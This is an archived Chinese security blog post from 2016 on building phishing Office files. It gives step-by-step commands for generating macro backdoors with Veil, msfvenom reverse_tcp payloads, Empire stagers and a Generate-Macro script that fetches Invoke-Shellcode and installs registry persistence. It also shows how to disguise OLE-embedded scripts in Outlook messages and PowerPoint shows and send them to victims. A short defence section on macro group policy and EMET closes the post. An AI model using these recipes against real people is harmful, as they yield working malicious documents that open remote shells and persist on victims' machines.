---
title: Office Phishing
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Office_Phishing.html
published_at: '2016-03-03'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- office
- phishing
summary: Office作为Windows平台下一种非常流行的办公软件，越来越多的APT攻击通过构造恶意Office文件来进行实施，这也是成功率也是比较高的一种攻击方式。当然最隐蔽，最有效的攻击方式就是通过Office办公套件的一些0day来实施攻击，但是这也同样存在一些弊端，首先不是所有人都拥有0day，其次那些已经公布的Xda...
license: 版权归原作者所有
content_hash: sha256:8a83133316b3345309c57dd2bbce50c074f6926f7959eac496a9d7b8c0c7e085
---

> **原文标题**：Office Phishing
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Office_Phishing.html>
> **发布日期**：2016-03-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![phishingq.png](./images/01.webp)

Office作为Windows平台下一种非常流行的办公软件，越来越多的APT攻击通过构造恶意Office文件来进行实施，这也是成功率也是比较高的一种攻击方式。当然最隐蔽，最有效的攻击方式就是通过Office办公套件的一些0day来实施攻击，但是这也同样存在一些弊端，首先不是所有人都拥有0day，其次那些已经公布的Xday可能只能针对某些固定版本的Office，所以本文重点不在如果使用Xday，而是对现在已知的一些构造Office Phishing File的方式及方法进行总结，希望对学习Hack的同学有所帮助，当然也希望，通过此文，小伙伴能避免遭受此类攻击。

## 0x00 Office 宏

宏是微软公司为其OFFICE软件包设计的一个特殊功能，软件设计者为了让人们在使用软件进行工作时，避免一再地重复相同的动作而设计出来的一种工具，它利用简单的语法，把常用的动作写成宏，当在工作时，就可以直接利用事先编好的宏自动运行，去完成某项特定的任务，而不必再重复相同的动作，目的是让用户文档中的一些任务自动化。但是宏在提供方便的同时，也存在很大的风险，其危害在Freebuf上也有过相关文章：[《MWI-5：利用Office宏下载键盘记录器的攻击活动分析》](http://www.freebuf.com/vuls/82511.html)，下文将会介绍几个知名工具构造宏后门的方式。

### 1、 Veil

测试使用powershell/shellcode_inject/virtual，选择以后直接generate

![1456452899826.png](./images/02.webp)

随便输入一个名字之后成功生成：

![1456452899826.png](./images/02.webp)

然后需要下载一个转换脚本：

```crmsh
☁  office  git clone https://github.com/khr0x40sh/MacroShop.git
```

使用下载的python脚本转换为VBA脚本：

```elixir
root@kali:~/script/MacroShop# python macro_safe.py /usr/share/veil-output/source/test.bat
```

![1456453396460.png](./images/03.webp)

之后将生成的内容添加到OFFice文件宏里面。创建宏，`注意选择宏的位置`为当前文档:

![1456457090118.png](./images/04.webp)

接下来选择Project 下面的Microsoft Word对象，选择Document->open,然后将生成的代码粘进去。要保存的代码如下图

> 这里注意一点，脚本生成的默认是打开表格的宏，所以，这里只要函数内容，注意打钩的。

![1456456818662.png](./images/05.webp)

之后保存为启用宏的Word文档或者doc文档。

开启监听：

```elixir
root@kali:~/Veil-Evasion# msfconsole -r /usr/share/veil-output/handlers/test_handler.rc
```

打开word文档会有此提示：

![1456455018140.png](./images/06.webp)

点击启用，则生成meterpreter会话。

![1456455314733.png](./images/07.webp)

### 2、 Nishang

nishang的使用早在[《使用powershell Client进行有效钓鱼》](http://drops.wooyun.org/tips/8568) 有所介绍，有兴趣的小伙伴可以再去看看。

### 3、 Metasploit

作为一个神器，Msf当然也可以生成VBA的后门文件，具体命令如下：

```routeros
☁  ~  msfvenom -p windows/meterpreter/reverse_tcp lhost=192.168.2.100 lport=8888 -e x86/shikata_ga_nai exitfunc=thread -f vba > vcode.txt
```

### 4、 Empire

```crystal
(Empire) > listeners
[!] No listeners currently active
(Empire: listeners) > execute
(Empire: listeners) > usestager macro
(Empire: stager/macro) > set Listener test
(Empire: stager/macro) > set OutFile /tmp/macro.txt
(Empire: stager/macro) > execute

[*] Stager output written out to: /tmp/macro.txt
```

将代码写入宏，执行可成功返回会话：

![1456461855134.png](./images/08.webp)

### 5、 Scripts

```crmsh
☁  office  git clone https://github.com/enigma0x3/Generate-Macro.git
```

使用方式如下：

```vhdl
PS C:\Users\Evi1cg\Desktop> . .\Generate-Macro.ps1
Enter URL of Invoke-Shellcode script (If you use GitHub, use the raw version): https://raw.githubusercontent.com/Ridter/Pentest/master/powershell/MyShell/Invoke-Shellcode.ps1
Enter IP Address: 192.168.2.111
Enter Port Number: 6666
Enter the name of the document (Do not include a file extension): Macro

--------Select Attack---------
1. Meterpreter Shell with Logon Persistence
2. Meterpreter Shell with Powershell Profile Persistence (Requires user to be local admin)
3. Meterpreter Shell with Alternate Data Stream Persistence
4. Meterpreter Shell with Scheduled Task Persistence
------------------------------
Select Attack Number & Press Enter: 1

--------Select Payload---------
1. Meterpreter Reverse HTTPS
2. Meterpreter Reverse HTTP
------------------------------
Select Payload Number & Press Enter: 2
Saved to file C:\Users\Evi1cg\Desktop\Macro.xls
Clean-up Script located at C:\Users\Evi1cg\Desktop\RegistryCleanup.ps1
```

![1456463259463.png](./images/09.webp)

运行Excel以后则生成meterpreter会话：

![1456474267717.png](./images/10.webp)

同时生成自启动后门：

![1456474434063.png](./images/11.webp)

> 具体键值为`HKCU\Software\Microsoft\Windows NT\CurrentVersion\Windows\Load`

清除后门可以使用如下命令：

```taggerscript
PS C:\Users\Evi1cg\Desktop> . .\RegistryCleanup.ps1
[*]Successfully Removed config.vbs from C:\Users\Public
[*]Successfully Removed Malicious Load entry from HKCU\Software\Microsoft\Windows NT\CurrentVersion\Windows
[!]Path not valid
[!]Path not valid
```

具体其他后门的使用，有兴趣的小伙伴可是自己实践一下。

其他Macro后门相关的脚本如下：

- [Old-Powershell-payload-Excel-Delivery](https://github.com/enigma0x3/Old-Powershell-payload-Excel-Delivery)
- [OutlookPersistence](https://github.com/enigma0x3/OutlookPersistence)
- [exe2vba.rb](https://raw.githubusercontent.com/OpenWireSec/metasploit/master/tools/exe2vba.rb)
- [unicorn](https://github.com/trustedsec/unicorn.git)

## 0x01 Office OLE

OLE是Object Linking and Embedding的缩写，即“对象链接与嵌入”，这是一种把一个文件的一部分嵌入到另一个文件之中的技术，此类攻击方式也被常常应用于APT中，其有一个好处就是不需要用户开启宏，及在禁用宏的情况下执行命令。

### 1、 Outlook OLE

@三好学生之前在Zone里面曾经有一个介绍：[Outlook OLE 钓鱼邮件利用介绍](http://zone.wooyun.org/content/24657)，本人在win10+offcie2016下作了测试，在这里做一下简单的介绍，制作此钓鱼文件步骤如下：
1、新建邮件，在设置文本格式处选择RTF：

![1456477310604.png](./images/12.webp)

2、选择插入->对象->Package，选择显示为图标：

![1456477530733.png](./images/13.webp)

3、然后将图标换为Word图标，并修改题注为迷惑性名称：

![1456477732233.png](./images/14.webp)

4、绑定指定程序或脚本；
5、将RTF再改为HTML ；
6、添加其他迷惑内容 ：

![1456477993049.png](./images/15.webp)

7、保存为test.msg ；
8、发送给受害者。
受害者运行以后会有以下提示：

![1456478112295.png](./images/16.webp)

点击是以后会弹：

![1456478138527.png](./images/17.webp)

点击打开，成功执行：

![1456478166046.png](./images/18.webp)

### 2、 PowerPoint OLE

通过PowerPoint演示文稿进行Phishing，同样不需要启用宏，制作步骤如下：
1、创建新的PowerPoint文件；
2、创建VBS脚本，为了简单演示，只写了一个弹框：

```stylus
Msgbox("test")
```

3、将VBS拖入PPT；
4、为VBS添加动画->OLE操作动作并选择激活，如下图：

![1456479431952.png](./images/19.webp)

5、选择动画窗格->效果选项：

![1456479494564.png](./images/20.webp)

6、选择计时->与上一动画同时：

![1456479567015.png](./images/21.webp)

7、为PPT添加内容；
8、另存为放映文件pps或者ppsx；
9、发送给受害者。

受害者打开会弹出如下提示框：

![1456480325295.png](./images/22.webp)

点击打开，执行脚本。

对于VBS后门，本文就不再详细描述怎么制作了，很多姿势小伙伴们可以自己搜集一下，比较好玩儿的请参考:[JavaScript Phishing](http://drops.wooyun.org/tips/12386)

对于VBS脚本可以使用这个脚本来进行加密：[ncode-and-Decode-a-VB](https://gallery.technet.microsoft.com/Encode-and-Decode-a-VB-a480d74c)

## 0x02 防御

关于通过Office宏或者OLE对象进行的攻击从90年代开始了，然而现在还在利用中，如何更好地防御此类攻击呢？
1、你可以教育你的员工不要点启用宏，不要随便乱点确定，不要随便下载不明文件等。
2、配置组策略，如果在域下，可以批量配置管理模板。

![2.jpg](./images/23.webp)

设置 Disable all except digitally signed macros：

![123.jpeg](./images/24.webp)

> 更多细节请看[这里](https://technet.microsoft.com/en-us/library/cc179039.aspx)

3、对于.msg、.rtf、.pps 后缀的文件要格外注意；
4、采用EMET，如果你不知道EMET是什么，可以[看这里](https://www.microsoft.com/en-us/download/details.aspx?id=50766&WT.mc_id=rss_windows_allproducts)。

> 以上方法来自于[it-s-time-to-secure-microsoft-office](https://medium.com/@networksecurity/it-s-time-to-secure-microsoft-office-be50ec2797e3#.612sh3mlk)，关于规划Office的VBA宏的安全设置请看[这里](https://msdn.microsoft.com/zh-cn/magazine/ee857085(office.15).aspx)。

## 0x03 小结

使用Office进行APT攻击的情形越来越多，在没有0day的情况下，我们应该至少对于以上类型的钓鱼攻击进行了解及防范，以上为个人所了解的几种构造Office钓鱼文件的方式，可能并不全面，如果小伙伴还有别的姿势，请不吝赐教。

## 0x04 参考

- <http://phishme.com/powerpoint-and-custom-actions/>
- <http://zone.wooyun.org/content/24657>
- <https://medium.com/@networksecurity/oleoutlook-bypass-almost-every-corporate-security-control-with-a-point-n-click-gui-37f4cbc107d0#.92vne7zgd>
- <https://www.youtube.com/watch?v=xm4PwyPCacw>
- <https://www.youtube.com/watch?v=j0CnVokavtI>
